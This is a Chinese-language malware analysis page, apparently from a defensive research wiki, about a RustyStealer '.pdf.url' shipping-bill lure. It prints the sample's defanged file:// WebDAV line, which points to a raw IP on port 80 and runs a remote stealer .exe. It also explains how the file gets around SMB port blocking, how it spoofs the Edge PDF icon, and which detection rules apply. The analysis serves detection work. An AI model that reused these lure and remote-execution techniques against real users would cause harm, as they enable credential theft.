---
title: "Windows 2026-06 RustyStealer 假提单 ReleaseSheet.pdf.url（@80 裸 IP WebDAV + msedge IconIndex=11 实样）"
type: sample_analysis
track: "密码框诱导"
platform: "Windows"
family: "RustyStealer"
sha256: "a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2"
first_seen: "2026-06-06"
source_pool: "live_malwarebazaar"
parent_event: "[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马.md"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\a49e44914ab0817e\a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2.url"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2.zip"
attack_surface: ["Windows-URL-WebDAV-Remote-Exec", "Windows-Edge-PDF-Icon-Spoof", "Windows-Credential-Stealer-Chain"]
coercion_mechanisms: ["shipping-bill-of-lading-release-lure", "edge-pdf-icon-index-11-spoofing"]
evasion_techniques: ["raw-ip-port-80-webdav-url", "msedge-iconindex-11-pdf-masquerade", "double-extension-pdf-url"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-06 RustyStealer 假提单 ReleaseSheet.pdf.url（@80 裸 IP WebDAV + msedge IconIndex=11 实样）

> **实测定位**：Wave 39 真实在野/权威归档样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2` |
| **原始交付文件名 / 归档** | `ReleaseSheet.pdf.url` |
| **归属家族 / 赛道** | `RustyStealer` / **密码框诱导**（`Windows`） |
| **首次捕获 / 归档日期** | `2026-06-06`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `240` 字节 |
| **本地落盘路径（永久留存）** | [a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/a49e44914ab0817e/a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2.url) |
| **本地归档路径** | [a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/a49e44914ab0817e0851039c1b41ab6e7022a26b9b4a083e39f2a789764124f2.zip) |
| **父级事件档案** | [[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]] |

## 2. 核心发现摘要

2026-06-06 捕获的 Rust 编写凭据窃密家族 **`RustyStealer`** 海运提单放行诱饵 `ReleaseSheet.pdf.url`（仅 249 字节）。文件巧妙结合双扩展名 `.pdf.url` 与 `msedge.exe IconIndex=11` 完美冒充 Edge PDF 文档，内嵌 **`URL=file://\\2[.]27[.]160[.]147@80\share\Jun_agrm_rate_confirm_Bol_Jun5[.]exe`**，利用 Windows WebClient 的 `@80` 语法绕过出口 445/SMB 封锁直接经 80 端口 WebDAV 远程执行窃密可执行体。

## 3. 逆向与静态结构实证

- `@80` WebDAV 绕过 445 封禁：`file://\\2[.]27[.]160[.]147@80\share\Jun_agrm_rate_confirm_Bol_Jun5[.]exe` 强制 Windows WebClient 走 HTTP 80 端口挂载远端共享目录并直接启动远程 `.exe`，完美穿透仅封禁 TCP 445 的企业边界防火墙。
- 逼真海运提单命名与 PDF 图标双保险：本地附件名 `ReleaseSheet.pdf.url` 搭配 `IconIndex=11`，远端载荷名则进一步伪装为 `Jun_agrm_rate_confirm_Bol_Jun5.exe`（6 月运费确认提单），精准打击国际货运与外贸从业者。

## 4. 完整诱导与攻击链还原

外贸物流邮件附带伪装 PDF 图标的 `ReleaseSheet.pdf.url` -> 双击通过 80 端口 WebDAV 无声挂载 `2[.]27[.]160[.]147@80\share` -> 启动远程 `RustyStealer` 窃取浏览器密码、Cookie、邮件客户端凭据与主机信息。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `3B-Agent`
- **攻击面标签**：`Windows-URL-WebDAV-Remote-Exec`, `Windows-Edge-PDF-Icon-Spoof`, `Windows-Credential-Stealer-Chain`
- **诱导心理机制**：`shipping-bill-of-lading-release-lure`, `edge-pdf-icon-index-11-spoofing`
- **对抗逃逸特征**：`raw-ip-port-80-webdav-url`, `msedge-iconindex-11-pdf-masquerade`, `double-extension-pdf-url`
- **分层落地判定**：`SG` 对 `.url` 文件出现 `file://\\<IP>@80` 或 `@SSL` 搭配 `msedge.exe` `IconIndex=11` 直接 100% 静态判黑；`HSDR` 阻断 `explorer.exe` 直接从 WebDAV `\DavWWWRoot` / `@80` 路径拉起未知 `.exe` 进程；`3B-Agent` 串联外贸单证场景拦截。
